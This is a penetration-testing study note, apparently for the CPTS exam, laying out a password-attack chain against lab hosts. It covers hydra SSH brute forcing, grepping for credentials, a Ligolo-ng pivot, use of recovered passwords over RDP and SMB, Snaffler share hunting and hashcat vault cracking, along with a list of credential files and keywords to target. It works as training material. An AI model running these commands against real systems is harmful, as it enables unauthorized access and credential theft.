```markdown
---
tags:
  - cpts
  - penetration-testing
  - "password-attacks"
date: "2023-10-15"
status: complete
difficulty: intermediate
---

# Password Attacks Workflow

> **🎯 Objective:** Demonstrate a complete penetration testing workflow that combines multiple password attack techniques to achieve domain compromise.

---

## 📋 Overview

This walkthrough represents a practical implementation of password attack methodologies, from initial foothold to complete domain compromise. The scenario shows how individual techniques work together in a real-world attack chain.

**Key Concepts:**
- Username enumeration
- SSH brute forcing
- Credential hunting
- Network pivoting
- Internal reconnaissance
- Share analysis
- Password vault cracking
- Privilege escalation
- Domain compromise

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
# Initial port scan
nmap -sV 10.129.234.116
```

### Service-Specific Enumeration
```bash
# SSH enumeration with hydra
hydra -L user.list -p 'Texas123!@#' ssh://10.129.234.116
```

### High-Value Targets to Search For

| File/Artifact | Why It Matters |
|---|---|
| `creds.txt` / `credentials.xml` | Plaintext credentials |
| `backup.zip` / `*.bak` / `*.old` | Forgotten sensitive data |
| `KeePass (*.kdbx)` | Password database |
| `web.config` / `config.php` | DB connection strings |
| `groups.xml` / `services.xml` | GPP Password (cpassword) |
| `id_rsa` / `id_ed25519` | SSH private keys |
| `database.yml` / `.env` | Framework DB configs |
| `*.vpn` / `*.ovpn` | VPN profiles |
| `unattend.xml` / `sysprep.inf` | Windows unattend creds |
| `NTDS.dit` / `SAM` / `SYSTEM` | Domain hash extraction |

> [!TIP] Keyword Search Strategy
> Always grep for these keywords in downloaded files:
> ```text
> password | passwd | pwd | secret | token | key | credential
> conn | connect | auth | login | admin | root | backup
> ```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| Weak SSH passwords | Compromise of initial foothold | High |
| Reused credentials | Internal network compromise | Medium |
| Unsecured shares | Exposure of sensitive data | High |
| Cracked password vaults | Access to additional accounts | High |

### Misconfiguration Checklist
- [ ] Weak SSH passwords
- [ ] Reused credentials across systems
- [ ] Insecure network shares
- [ ] Vulnerable password managers

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: Initial Reconnaissance & Foothold
```bash
# Username generation with username-anarchy
./username-anarchy Betty Jayde > user.list

# SSH brute force attack
hydra -L user.list -p 'Texas123!@#' ssh://10.129.234.116
```

### Attack Vector 2: Credential Hunting
```bash
# Bash history analysis
grep 'pass' -r /home/ 2>/dev/null

# Extracted credentials
ssh hwilliam@file01 -p dealer-screwed-gym1
```

### Attack Vector 3: Network Pivoting
```bash
# Ligolo-ng setup and network routing configuration
sudo ./proxy -selfcert
./agent -connect ATTACK_IP:11601 --ignore-cert
ligolo-ng » session
? Specify a session : jbetty@DMZ01 - 10.129.234.116:35974
[Agent : jbetty@DMZ01] » autoroute
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
# Credential validation with NetExec
netexec rdp hosts -u hwilliam -p 'dealer-screwed-gym1'
xfreerdp /v:172.16.119.7 /u:hwilliam /p:'dealer-screwed-gym1' /dynamic-resolution /drive:linux,.
```

### Persistence & Lateral Movement
```bash
# Share analysis with Snaffler
Snaffler.exe -u -s -n FILE01.nexura.htb
netexec smb hosts -u hwilliam -p 'dealer-screwed-gym1' --shares

# Password vault cracking
hashcat -m 5200 Employee-Passwords_OLD.psafe3 /usr/share/wordlists/rockyou.txt.gz
```

---

## 🗺️ Exam Mental Model

```text
Initial Recon → SSH Brute Force → Credential Hunting → Pivoting → Internal Enum → Share Analysis → Password Vault Cracking → Privilege Escalation → Domain Compromise
```

> [!SUCCESS] Password Attacks Rule of Thumb
> Each phase builds on the previous one, leading to full domain compromise.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| Weak SSH passwords | Monitor authentication failures | Enforce strong password policies |
| Reused credentials | Implement multi-factor authentication | Use unique passwords for each system |
| Unsecured shares | Segment network to restrict access | Encrypt sensitive data |
| Cracked password vaults | Regularly update and rotate master passwords | Use secure password managers |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. Initial reconnaissance is critical for identifying weak points.
> 2. Credential reuse can lead to widespread compromise.
> 3. Network pivoting allows lateral movement within the network.
> 4. Password vaults are valuable targets but can be cracked with proper tools.

---

## 🔗 Related Topics

- [[Initial Reconnaissance]]
- [[Credential Hunting]]
- [[Network Pivoting]]
- [[Internal Enumeration]]
- [[Password Vault Cracking]]

---

## 🧪 Practice

- [ ] HTB Room: Password Attacks
- [ ] CTF Challenge: Capture the Flag with Passwords
- [ ] Reproduce exploit manually without tools
```